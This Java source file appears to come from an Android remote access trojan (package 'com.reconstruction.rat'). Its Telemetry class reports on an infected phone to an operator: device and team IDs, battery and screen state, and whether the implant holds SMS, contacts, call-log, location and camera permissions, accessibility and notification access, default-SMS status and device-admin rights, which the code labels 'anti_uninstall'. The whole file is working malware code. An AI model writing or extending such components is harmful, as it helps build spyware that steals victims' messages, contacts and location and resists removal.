package com.reconstruction.rat.network;

import android.app.admin.DevicePolicyManager;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

import com.reconstruction.rat.collectors.DeviceInfo;
import com.reconstruction.rat.config.Config;
import com.reconstruction.rat.config.Prefs;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;

public final class Telemetry {

    private final Context context;
    private final Prefs prefs;

    public Telemetry(Context context) {
        this.context = context.getApplicationContext();
        this.prefs = new Prefs(this.context);
    }

    public JSONObject build() {
        JSONObject json = new JSONObject();
        try {
            json.put("device_id", prefs.deviceId());
            json.put("team_id", prefs.teamId());
            json.put("device_type", Config.DEVICE_TYPE);

            json.put("battery_level", batteryLevel());
            json.put("is_charging", isCharging());
            json.put("screen_on", isScreenOn());
            json.put("battery_optimized", isBatteryOptimized());

            json.put("sms", has("android.permission.READ_SMS"));
            json.put("phone", has("android.permission.READ_PHONE_STATE"));
            json.put("call_log", has("android.permission.READ_CALL_LOG"));
            json.put("contacts", has("android.permission.READ_CONTACTS"));
            json.put("notifications", notificationAccess());
            json.put("accessibility", accessibilityEnabled());
            json.put("default_sms", isDefaultSms());
            json.put("anti_uninstall", isDeviceAdminActive());
            json.put("permissions", grantedPermissions());

            json.put("model", Build.MODEL);
            json.put("manufacturer", Build.MANUFACTURER);
            json.put("sdk", Build.VERSION.SDK_INT);
            json.put("release", Build.VERSION.RELEASE);
            json.put("device", DeviceInfo.summary(context));
        } catch (Exception ignored) {
        }
        return json;
    }

    private int batteryLevel() {
        BatteryManager manager = (BatteryManager) context.getSystemService(Context.BATTERY_SERVICE);
        return manager == null ? -1 : manager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
    }

    private boolean isCharging() {
        Intent battery = context.registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
        if (battery == null) {
            return false;
        }
        int status = battery.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
        return status == BatteryManager.BATTERY_STATUS_CHARGING
                || status == BatteryManager.BATTERY_STATUS_FULL;
    }

    private boolean isScreenOn() {
        PowerManager pm = (PowerManager) context.getSystemService(Context.POWER_SERVICE);
        return pm != null && pm.isInteractive();
    }

    private boolean isBatteryOptimized() {
        PowerManager pm = (PowerManager) context.getSystemService(Context.POWER_SERVICE);
        return pm != null && !pm.isIgnoringBatteryOptimizations(context.getPackageName());
    }

    private boolean has(String permission) {
        return context.checkSelfPermission(permission) == PackageManager.PERMISSION_GRANTED;
    }

    private boolean notificationAccess() {
        String flat = Settings.Secure.getString(context.getContentResolver(), "enabled_notification_listeners");
        return flat != null && flat.contains(context.getPackageName());
    }

    private boolean accessibilityEnabled() {
        String flat = Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return flat != null && flat.contains(context.getPackageName());
    }

    private boolean isDefaultSms() {
        try {
            String current = android.provider.Telephony.Sms.getDefaultSmsPackage(context);
            return context.getPackageName().equals(current);
        } catch (Exception e) {
            return false;
        }
    }

    private boolean isDeviceAdminActive() {
        DevicePolicyManager dpm = (DevicePolicyManager) context.getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (dpm == null) {
            return false;
        }
        for (android.content.ComponentName component : dpm.getActiveAdmins()) {
            if (component.getPackageName().equals(context.getPackageName())) {
                return true;
            }
        }
        return false;
    }

    private JSONArray grantedPermissions() {
        JSONArray array = new JSONArray();
        List<String> wanted = new ArrayList<>();
        wanted.add("android.permission.READ_SMS");
        wanted.add("android.permission.SEND_SMS");
        wanted.add("android.permission.READ_CONTACTS");
        wanted.add("android.permission.READ_CALL_LOG");
        wanted.add("android.permission.READ_PHONE_STATE");
        wanted.add("android.permission.ACCESS_FINE_LOCATION");
        wanted.add("android.permission.CAMERA");
        wanted.add("android.permission.POST_NOTIFICATIONS");
        for (String permission : wanted) {
            if (has(permission)) {
                array.put(permission);
            }
        }
        return array;
    }
}
